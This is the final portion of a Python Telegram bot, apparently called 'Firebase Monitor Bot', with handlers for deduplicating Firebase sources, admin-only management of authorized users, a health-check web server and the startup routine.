@dp.callback_query(F.data == "fb_dedup")
async def cb_fb_dedup(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    removed = _fb_dedup()
    await c.message.edit_text(
        f"🔁 Removed <b>{removed}</b> duplicate Firebase source(s).",
        reply_markup=kb_home()
    )

# ── AUTH USERS ────────────────────────────────────────────────────────────────
@dp.callback_query(F.data == "auth_list")
async def cb_auth_list(c: types.CallbackQuery):
    if c.from_user.id != ADMIN_ID: await _deny(c); return
    await c.answer()
    data = _auth_load()
    if not data:
        await c.message.edit_text(
            "<b>👥 Authorized Users</b>\n<code>{BAR}</code>\nNo extra users added.\nOnly admin has access.",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [_btn("➕ Add User","auth_add"), _btn("🏠 Home","home")]
            ])
        ); return
    await c.message.edit_text(
        f"<b>👥 Authorized Users — {len(data)}</b>\n<code>{BAR}</code>",
        reply_markup=kb_auth_list(data)
    )

@dp.callback_query(F.data == "auth_add")
async def cb_auth_add(c: types.CallbackQuery, state: FSMContext):
    if c.from_user.id != ADMIN_ID: await _deny(c); return
    await c.answer(); await state.set_state(S.WAIT_AUTH_UN)
    await c.message.edit_text(
        "Send the Telegram <b>username</b> to authorize.\nExample: <code>@username</code>",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("❌ Cancel","home")]]),
    )

@dp.message(S.WAIT_AUTH_UN)
async def h_auth_un(m: types.Message, state: FSMContext):
    if m.from_user.id != ADMIN_ID: await _deny_msg(m); return
    un = (m.text or "").strip().lstrip("@")
    await state.clear()
    if not un:
        await m.answer("Invalid username.", reply_markup=kb_home()); return
    if _auth_add(un):
        await m.answer(f"✅ @{un} authorized.", reply_markup=kb_home())
    else:
        await m.answer(f"⚠️ @{un} already authorized.", reply_markup=kb_home())

@dp.callback_query(F.data.startswith("auth_rm:"))
async def cb_auth_rm(c: types.CallbackQuery):
    if c.from_user.id != ADMIN_ID: await _deny(c); return
    await c.answer()
    idx  = int(c.data.split(":")[1])
    data = _auth_load()
    if idx >= len(data):
        await c.message.edit_text("Not found.", reply_markup=kb_back()); return
    un = data[idx]["username"]
    _auth_remove(un)
    await c.message.edit_text(f"✅ Removed @{un}.", reply_markup=kb_home())

# ── HEALTH SERVER ─────────────────────────────────────────────────────────────
async def _health(r: _web.Request) -> _web.Response:
    return _web.Response(text="ok")

async def _start_web():
    app = _web.Application()
    app.router.add_get("/",       _health)
    app.router.add_get("/health", _health)
    runner = _web.AppRunner(app)
    await runner.setup()
    port = int(os.getenv("PORT", 10000))
    await _web.TCPSite(runner, "0.0.0.0", port).start()
    log.info(f"Health server :{port}")

# ── ENTRY ─────────────────────────────────────────────────────────────────────
async def _main():
    log.info(f"Firebase Monitor Bot — admin={ADMIN_ID} | data={_DATA_DIR}")
    _rebuild_index()
    await bot.delete_webhook(drop_pending_updates=True)
    await dp.start_polling(bot)

async def _run_all():
    await asyncio.gather(_start_web(), _main())

if __name__ == "__main__":
    try:
        asyncio.run(_run_all())
    except (KeyboardInterrupt, SystemExit):
        pass
    except Exception as e:
        log.error(f"Fatal: {e}\n{traceback.format_exc()}")
